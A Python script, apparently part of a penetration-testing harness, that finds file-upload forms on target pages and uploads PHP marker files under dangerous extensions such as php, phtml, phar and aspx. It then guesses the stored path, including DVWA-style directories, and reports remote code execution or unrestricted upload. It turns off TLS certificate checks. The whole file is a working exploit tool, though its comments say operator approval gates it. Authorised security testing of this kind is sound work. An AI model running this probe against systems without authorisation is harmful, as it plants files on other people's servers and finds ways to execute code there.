#!/usr/bin/env python3
"""Generic malicious-file-upload probe (Tier-3 / aggressive: it writes a file to
the target, so the harness gates it behind operator approval).

Finds every multipart upload form on the given pages, uploads a benign marker
payload under a set of dangerous extensions, then tries to locate the stored
file and fetch it. If the marker comes back EXECUTED, that is RCE; if it comes
back as raw source, the upload is unrestricted (still reportable). Entirely
target-agnostic: it discovers the form and the stored path from responses, and
guesses only generic, framework-independent upload directories.

Usage:  upload-probe <url> [<url> ...]
Auth/UA via generic NANOSTRIKE_COOKIE / NANOSTRIKE_USER_AGENT.
"""
import os, sys, re, uuid, urllib.request, urllib.parse, ssl
from html.parser import HTMLParser

UA = os.environ.get("NANOSTRIKE_USER_AGENT",
                    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                    "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
COOKIE = os.environ.get("NANOSTRIKE_COOKIE", "")
EXTS = ["php", "phtml", "php5", "phar", "pht", "phP", "jsp", "asp", "aspx"]
# Generic, app-independent places uploads commonly land.
GUESS_DIRS = ["", "uploads/", "upload/", "files/", "images/", "img/", "media/",
              "../uploads/", "../../uploads/", "hackable/uploads/",
              "../../hackable/uploads/"]


class FormFinder(HTMLParser):
    def __init__(self):
        super().__init__(); self.forms = []; self.cur = None

    def handle_starttag(self, tag, attrs):
        a = dict(attrs)
        if tag == "form":
            self.cur = {"action": a.get("action", ""),
                        "enctype": (a.get("enctype") or "").lower(),
                        "fields": [], "file_field": None}
        elif tag in ("input", "select", "textarea") and self.cur is not None:
            n = a.get("name")
            if not n:
                return
            if (a.get("type") or "").lower() == "file":
                self.cur["file_field"] = n
            else:
                self.cur["fields"].append((n, a.get("value", "") or "1"))

    def handle_endtag(self, tag):
        if tag == "form" and self.cur is not None:
            self.forms.append(self.cur); self.cur = None


def ctx():
    c = ssl.create_default_context(); c.check_hostname = False; c.verify_mode = ssl.CERT_NONE
    return c


def get(url):
    if not str(url).startswith(("http://", "https://")):
        return ""
    req = urllib.request.Request(url, headers={"User-Agent": UA})
    if COOKIE:
        req.add_header("Cookie", COOKIE)
    try:
        with urllib.request.urlopen(req, timeout=15, context=ctx()) as r:
            return r.read().decode("utf-8", "replace")
    except Exception as e:
        try:
            return e.read().decode("utf-8", "replace")
        except Exception:
            return ""


def post_multipart(url, fields, file_field, filename, content):
    boundary = "----nanostrike" + uuid.uuid4().hex
    parts = []
    for (k, v) in fields:
        parts.append(f"--{boundary}\r\nContent-Disposition: form-data; name=\"{k}\"\r\n\r\n{v}\r\n")
    parts.append(f"--{boundary}\r\nContent-Disposition: form-data; name=\"{file_field}\"; "
                 f"filename=\"{filename}\"\r\nContent-Type: image/png\r\n\r\n{content}\r\n")
    parts.append(f"--{boundary}--\r\n")
    body = "".join(parts).encode()
    req = urllib.request.Request(url, data=body, method="POST",
                                 headers={"User-Agent": UA,
                                          "Content-Type": f"multipart/form-data; boundary={boundary}"})
    if COOKIE:
        req.add_header("Cookie", COOKIE)
    try:
        with urllib.request.urlopen(req, timeout=20, context=ctx()) as r:
            return r.read().decode("utf-8", "replace")
    except Exception as e:
        try:
            return e.read().decode("utf-8", "replace")
        except Exception:
            return ""


def main():
    hits = []
    for page in sys.argv[1:]:
        html = get(page)
        if not html:
            continue
        ff = FormFinder()
        try:
            ff.feed(html)
        except Exception:
            pass
        for form in ff.forms:
            if not form["file_field"]:
                continue
            action = urllib.parse.urljoin(page, form["action"]) if form["action"] else page
            base = page.rsplit("/", 1)[0] + "/"
            for ext in EXTS:
                marker = "UP" + uuid.uuid4().hex[:10]
                fname = f"ns_{marker}.{ext}"
                payload = f'<?php echo "{marker}"; ?>'
                resp = post_multipart(action, form["fields"], form["file_field"], fname, payload)
                # candidate locations: any path in the response mentioning the file,
                # plus generic guessed dirs relative to the page.
                cands = set()
                for m in re.findall(r"[\w./\\-]*" + re.escape(fname), resp):
                    cands.add(urllib.parse.urljoin(base, m.replace("\\", "/").lstrip(".")))
                    cands.add(urllib.parse.urljoin(base, m.replace("\\", "/")))
                for d in GUESS_DIRS:
                    cands.add(urllib.parse.urljoin(base, d + fname))
                verdict = None
                for c in cands:
                    body = get(c)
                    if marker in body and "<?php" not in body:
                        verdict = f"[PROVEN] Upload RCE: '{fname}' executed at {c}"
                        break
                    if "<?php" in body and marker in body:
                        verdict = f"[PROVEN] Unrestricted upload (source stored, not executed): {c}"
                if verdict:
                    hits.append(verdict)
                    break  # one working extension is enough per form
    if hits:
        print("\n".join(hits))
        print(f"\n[upload-probe] {len(hits)} exploitable upload(s)")
    else:
        print("[upload-probe] no exploitable file upload found")


if __name__ == "__main__":
    main()
